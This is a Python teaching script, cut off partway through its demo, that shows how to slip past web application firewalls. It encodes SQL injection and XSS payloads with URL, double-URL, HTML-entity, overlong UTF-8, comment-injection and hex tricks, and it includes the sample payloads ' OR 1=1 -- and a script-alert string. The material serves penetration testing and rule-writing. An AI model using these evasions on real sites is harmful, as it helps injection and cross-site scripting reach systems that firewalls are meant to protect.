"""
Today I Learned Example: Bypassing WAFs via Character Encoding
Date: 2026-12-03
"""

# Educational Script: Bypassing WAFs via Character Encoding
# ============================================================
# PURPOSE: Demonstrates how Web Application Firewalls (WAFs) can be
# bypassed using various character encoding techniques. This knowledge
# is essential for security professionals performing penetration testing
# and for developers building more robust WAF rules.
#
# LEGAL NOTICE: Use only on systems you own or have explicit written
# permission to test. Unauthorized testing is illegal.
#
# BEST PRACTICES:
# - Always obtain written authorization before testing
# - Document all findings and report to the system owner
# - Use this knowledge to IMPROVE defenses, not to attack systems

import urllib.parse
import html
import codecs
import binascii

# ── Technique 1: URL Encoding ────────────────────────────────────────────────
# WAFs often look for literal strings like "SELECT", "UNION", "<script>".
# URL-encoding characters converts them to %XX hex form.
# A naive WAF checking for raw keywords will miss encoded variants.

def url_encode_payload(payload: str) -> str:
    """Percent-encodes every character in the payload (full encoding)."""
    return "".join(f"%{ord(c):02X}" for c in payload)

# ── Technique 2: Double URL Encoding ─────────────────────────────────────────
# Some WAFs decode a URL once before inspecting it.
# Double-encoding means the WAF sees %2527 → decodes to %27 (still encoded)
# so the literal quote never appears at inspection time.

def double_url_encode(payload: str) -> str:
    """Encodes each character, then encodes the '%' sign again."""
    single = url_encode_payload(payload)
    return single.replace("%", "%25")

# ── Technique 3: HTML Entity Encoding ────────────────────────────────────────
# Relevant in reflected/stored XSS contexts inside HTML.
# Browsers interpret &lt; as '<', but a WAF scanning raw bytes may not.

def html_entity_encode(payload: str) -> str:
    """Converts characters to named/numeric HTML entities."""
    return "".join(f"&#{ord(c)};" for c in payload)

# ── Technique 4: Unicode / UTF-8 Overlong Encoding ───────────────────────────
# Some parsers accept non-standard UTF-8 sequences that map to ASCII values.
# Example: '/' can be represented as %C0%AF in overlong UTF-8.
# NOTE: Modern systems reject overlongs per RFC 3629, but legacy apps may not.

OVERLONG_MAP = {
    "'": "%C0%A7",   # overlong UTF-8 for 0x27
    "/": "%C0%AF",   # overlong UTF-8 for 0x2F
    ".": "%C0%AE",   # overlong UTF-8 for 0x2E
    " ": "%C0%A0",   # overlong UTF-8 for 0x20
}

def overlong_utf8_encode(payload: str) -> str:
    """Replaces select chars with their overlong UTF-8 percent-encoded form."""
    return "".join(OVERLONG_MAP.get(c, c) for c in payload)

# ── Technique 5: Mixed Case + Comment Injection ───────────────────────────────
# SQL keywords are case-insensitive. Inserting inline SQL comments /**/ breaks
# simple string-match rules while keeping the query semantically valid.

def sql_obfuscate(payload: str) -> str:
    """Alternates case and injects SQL comments to evade keyword detection."""
    result = ""
    for i, c in enumerate(payload):
        result += c.upper() if i % 2 == 0 else c.lower()
    # Insert /**/ between SQL keywords as an additional bypass layer
    return result.replace(" ", "/**/")

# ── Technique 6: Hex Encoding for SQL ────────────────────────────────────────
# MySQL/MSSQL accept hex literals (0x41 = 'A'). A WAF looking for string
# literals in quotes won't match hex-encoded equivalents.

def sql_hex_encode(value: str) -> str:
    """Converts a string to its SQL hex literal representation."""
    hex_val = binascii.hexlify(value.encode()).decode()
    return f"0x{hex_val}"

# ── Demonstration ─────────────────────────────────────────────────────────────

if __name__ == "__main__":
    sql_payload  = "' OR 1=1 --"
    xss_payload  = "<script>alert('xss')</script>"

    print("=" * 60)
    print("WAF BYPASS VIA CHARACTER ENCODING — EDUCATIONAL DEMO")
    print("=" * 60)

    print(f"\n[Original
